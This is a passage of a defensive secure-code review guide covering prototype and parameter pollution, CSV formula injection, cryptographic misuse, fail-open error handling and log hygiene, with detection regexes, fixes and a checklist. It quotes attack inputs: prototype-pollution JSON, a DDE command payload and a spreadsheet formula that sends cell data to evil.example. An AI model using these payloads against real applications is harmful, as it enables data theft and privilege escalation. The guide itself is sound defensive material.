        provider.refund(payment_id, amount, idempotency_key=request_key)
        state = "done"
    except provider.Declined:                    # a clear "no" is the only thing that frees the amount
        state = "failed"
    except provider.Unknown:                     # timeout, broken connection, 5xx: it may have happened
        return "pending"                         # a job repeats step 2 with the same key
    with db.transaction():                       # 3. settle: only a pending row moves
        db.run("UPDATE refunds SET state = ? WHERE request_key = ? AND state = 'pending'", state, request_key)
    return state
```

## 14a. Prototype pollution and parameter pollution (CWE-1321, CWE-235)

**Prototype pollution exploit (Node).** 1) Send `{"__proto__": {"isAdmin": true}}` or `{"constructor": {"prototype": {"isAdmin": true}}}` in JSON, or `?__proto__[isAdmin]=true` in a query string. 2) Middleware or a handler deep-merges it into an object (`_.merge`, `_.defaultsDeep`, `$.extend(true, ...)`, `deepmerge`, hand-rolled `merge(target, src)` loops, `set(obj, req.body.path, value)`). 3) `Object.prototype.isAdmin` is now `true` for **every** object in the process, so `if (user.isAdmin)` passes for everyone; other gadgets give RCE (polluted `shell`/`env`/`NODE_OPTIONS` reaching `child_process`, template-engine options such as EJS `outputFunctionName`/`escapeFunction`) or DoS. Client-side variants pollute from `location.hash`/query parsers into DOM-XSS gadgets.

**Indicators.**
```
rg -n "_\.(merge|mergeWith|defaultsDeep|set|setWith|zipObjectDeep)\(|[$]\.extend\( *true|deepmerge|merge-deep|deep-extend|dot-prop|set-value|Object\.assign\(\w+, *req\.|for *\(const +\w+ +in +(src|source|req\.)" .
```
**Fix.** Never deep-merge request data into existing objects; validate the body against a schema (zod/ajv with `additionalProperties: false`) and copy allowlisted fields. In merge/set helpers, skip `__proto__`, `constructor`, `prototype` keys. Use `Object.create(null)` or `Map` for user-keyed dictionaries. Keep lodash and friends patched. As defence in depth: `node --disable-proto=delete` and `Object.freeze(Object.prototype)` at startup (test for breakage).

**HTTP parameter pollution exploit.** `?amount=10&amount=1000` or `role=user&role=admin`: the WAF or validator reads the first value, the app reads the last, or Express/`qs` turns duplicates into an array (`["user","admin"]`) that slips past `=== 'admin'`/string checks and later coerces. Also `?user[id]=5` becoming an object (`qs` nesting), JSON bodies with duplicate keys parsed differently by gateway and service, and server-side requests built by string concatenation (`"/api?acct=" + input` with input `1&admin=true`). **Fix:** validate types strictly (reject arrays/objects where a scalar is expected), set the parser to simple mode where nesting isn't needed (`app.set('query parser', 'simple')`, verify for your Express version), build outbound query strings with `URLSearchParams`/`urlencode`, and make every layer use the same parser.

## 14b. CSV / formula injection (CWE-1236)

**Exploit.** 1) The attacker sets their name or a ticket title to `=HYPERLINK("https://evil.example/?d="&A2&B2,"Click")` or a `=cmd|' /C calc'!A0`-style DDE payload. 2) An admin exports users or tickets to CSV/XLSX and opens it in Excel/LibreOffice/Sheets. 3) The formula exfiltrates neighbouring cells when clicked, or (on old/misconfigured clients) runs commands after warnings.

**Indicators.** CSV/XLSX export code (`csv.writer`, `fputcsv`, `json2csv`, `papaparse.unparse`, `CSVPrinter`, `exceljs`, `openpyxl`) writing user-controlled fields without escaping.

**Fix.** For every cell from user data that begins with `=`, `+`, `-`, `@`, tab (`0x09`) or carriage return (`0x0D`), prefix a single quote `'` (and quote the field; escape embedded quotes per RFC 4180). Apply it after any trimming. For XLSX libraries, write values as strings, not formulas. Document that numeric negatives may need a typed column instead of escaping.

## 15. Cryptographic misuse (A04:2025)

| Indicator | Why it's broken | Fix |
|---|---|---|
| `AES/ECB`, `MODE_ECB`, `Cipher.getInstance("AES")` (Java defaults to ECB) | Reveals patterns, no integrity | AES-256-GCM or ChaCha20-Poly1305; or libsodium/Tink |
| Static, zero or counter-reused IV/nonce (`iv = b'\x00'*16`, `nonce = "123..."`) | Nonce reuse in GCM is catastrophic (key-stream and auth-key recovery) | Random 96-bit nonce per message (or a misuse-resistant AEAD such as AES-GCM-SIV) |
| CBC without MAC; MAC-then-encrypt | Padding oracles | AEAD |
| `Math.random()`, `random.random()`, `rand()`, `new Random()`, `uuid1` for tokens or keys | Predictable | `crypto.randomBytes`/`crypto.randomUUID`, Python `secrets`, `SecureRandom`, `random_bytes` |
| MD5/SHA-1 for passwords or signatures | Collisions, fast cracking | See authn-sessions-tokens.md; SHA-256+ for integrity, HMAC for auth |
| `==` on MACs or tokens | Timing oracle | `hmac.compare_digest`, `crypto.timingSafeEqual`, `MessageDigest.isEqual`, `hash_equals` |
| Hardcoded keys, keys in repo or env files committed | Key compromise | KMS or secret manager; rotation |
| `verify=False`, `rejectUnauthorized: false`, `InsecureSkipVerify: true`, `TrustAllCerts`, `CURLOPT_SSL_VERIFYPEER => false` | MITM | Keep verification on; pin a CA bundle if needed |
| TLS 1.0/1.1, `SSLv3`, RC4/3DES/CBC-SHA1 suites | Weak transport | TLS 1.2+ (prefer 1.3), AEAD-only suites; Mozilla "intermediate" profile (verify current values at ssl-config.mozilla.org) |
| RSA PKCS#1 v1.5 encryption, RSA < 2048 | Oracles, weak keys | RSA-OAEP ≥2048 or X25519/ECDH; Ed25519/ECDSA P-256 for signatures |
| Homemade crypto or "encryption" via XOR/base64 | Not crypto | A vetted library |

```
rg -n "ECB|Cipher\.getInstance\(\"AES\"\)|iv *= *(b?['\"]|bytes\(16\)|new byte\[16\])|Math\.random\(|random\.(random|randint)\(|new Random\(|verify *= *False|rejectUnauthorized: *false|InsecureSkipVerify: *true|TLSv1(\.1)?['\"]|SSLv3|createCipher\(" .
```

## 16. Error handling and logging (A10:2025 + A09:2025)

**A10 exploits.** **Fail-open:** an exception in an auth, permission, signature or license check falls into `catch` that returns allow or continues. A DB error mid-transfer with no rollback enables double-spend. Resources aren't released after an exception (DoS). Verbose errors (stack traces, SQL errors, file paths, framework versions) help SQLi and recon. Unchecked return values (`verify()` result ignored). Null dereference crashes.

**Indicators.**
```
rg -n "except *(Exception)?:\s*(pass|continue|return True)|except.*:\s*$|catch *\([^)]*\) *\{\s*\}|catch *\{\s*\}|catch.*\{\s*return (true|next\(\))|on_error.*allow|rescue *=> *e\s*$|rescue nil|_ = .*Verify|err *!= *nil *\{\s*\}|\.printStackTrace\(\)|DEBUG *= *True|app\.debug *= *True|stack: *err\.stack|res\.(send|json)\(err\)|includeStacktrace|customErrors mode=\"Off\"|display_errors *= *On" .
```
**Fix.**
- **Fail closed:** wrap security decisions so that any exception denies. Roll back whole transactions on error. Check every return value of verification functions.
  ```python
  # VULNERABLE
  try: allowed = policy.check(user, obj)
  except Exception: allowed = True
  # FIXED
  try: allowed = policy.check(user, obj)
  except Exception: log.exception("authz error", extra={"cid": cid}); allowed = False
  ```
- One global exception handler returns a generic message plus a correlation ID. No stack traces, SQL or internal paths in responses. Debug off in production.
- Rate-limit and aggregate repeated errors; monitor error spikes.

**Logging (A09).**
- Log (who, what, when, where, outcome): authentication success and failure, MFA events, access-control denials, input-validation failures, admin actions, privilege changes, deserialization and signature failures, rate-limit triggers.
- **Never log** passwords, OTPs, session IDs, tokens (JWT, OAuth, API keys), full PANs, secrets, connection strings, or full prompt/response bodies with PII. Watch request-dumping middleware (`morgan('combined')` with auth headers, `logging.debug(request.headers)`, `log.info(req.body)`).
- **Log injection (CWE-117):** neutralize CR/LF (and ANSI escapes) in user-controlled fields, or use structured JSON logging that encodes them. Parameterized logging alone does not stop forged lines in plain-text logs. Beware lookup-style injection in logging frameworks (Log4Shell lineage) and keep them patched.
- Protect log integrity and access, and ship logs off-host.
```
rg -n -i '\b(console|logger|log)\.(log|info|debug|warn|error)\(.*(password|passwd|secret|token|authorization|cookie|card|ssn|api_?key)' .
rg -n 'console\.log\(req\.(body|headers)|logger\.\w+\(.*request\.(headers|body|data)|morgan\(.combined' .
```

---

## Checklist

- [ ] Every escape-hatch sink (`innerHTML`, `dangerouslySetInnerHTML`, `v-html`, `|safe`, `bypassSecurityTrust*`, `html_safe`, `Html.Raw`, `text/template`, `render_template_string`) traced; user data sanitized or encoded for the context
- [ ] URL attributes and redirects restricted to http(s) or relative paths; open-redirect checks reject `//` and `/\`
- [ ] Strict nonce/hash CSP as a header (per-response nonce, `object-src 'none'`, `base-uri 'none'`, `frame-ancestors`), reporting configured; Trusted Types where feasible
- [ ] CSRF: Fetch Metadata + exact Origin fallback, or synchronizer / signed double-submit; no state-changing GETs; every `csrf.disable` or exempt justified
- [ ] CORS: exact-match allowlist, `Vary: Origin`, no reflected origin with credentials, no `null`, no suffix or regex bugs
- [ ] Header set per the table; `X-Powered-By` removed; `no-store` on sensitive responses
- [ ] postMessage listeners check `e.origin` exactly; no `'*'` target with sensitive data; no tokens or PII in web storage
- [ ] Third-party scripts have SRI or are self-hosted; payment-page script inventory (PCI 6.4.3) and tamper detection (11.6.1) flagged for manual verification
- [ ] DOMPurify config not widened (`ADD_TAGS`/`ADD_ATTR`/URI regex), no mutation after sanitizing, library current
- [ ] Uploads: allowlist + magic bytes, random names, outside the webroot, size caps, sandbox domain, `attachment` + `nosniff`; SVG converted or sanitized and never served inline from the app origin
- [ ] Archive extraction is zip-slip safe (resolved path inside dest, links rejected, size/count caps)
- [ ] Email templates auto-escape; HTML-to-PDF renderers run without JS/`file://`/internal network access
- [ ] No deep merge of request data; `__proto__`/`constructor`/`prototype` keys blocked; scalar params type-checked (no array/object smuggling); outbound query strings built with an encoder
- [ ] CSV/XLSX exports neutralize cells starting with `=`, `+`, `-`, `@`, tab, CR
- [ ] File paths and URLs decoded first, then checked, and the checked value is the one used; paths canonicalized and prefix-checked, or replaced by ID mapping
- [ ] Proxy chain uses HTTP/2 end-to-end or rejects ambiguous CL/TE; dynamic responses `no-store, private`; unkeyed headers not reflected
- [ ] Cookie-authenticated JSON APIs refuse non-JSON content types and method overrides; back ends fail closed when a gateway header is missing; authenticated API responses are `no-store`/`private` and never keyed without the user
- [ ] Host header allowlisted; absolute URLs built from config
- [ ] Money and limit flows atomic (conditional UPDATE, unique constraints, row locks), idempotency keys on payment and order APIs, server-side prices and state machine
- [ ] Crypto: AEAD with unique nonces, CSPRNG for tokens, constant-time compares, TLS verification on, TLS 1.2+
- [ ] Security decisions fail closed; no empty catch around auth; transactions roll back; generic errors with a correlation ID; debug off
- [ ] Security events logged; no secrets or PII in logs; CR/LF neutralized or structured logging
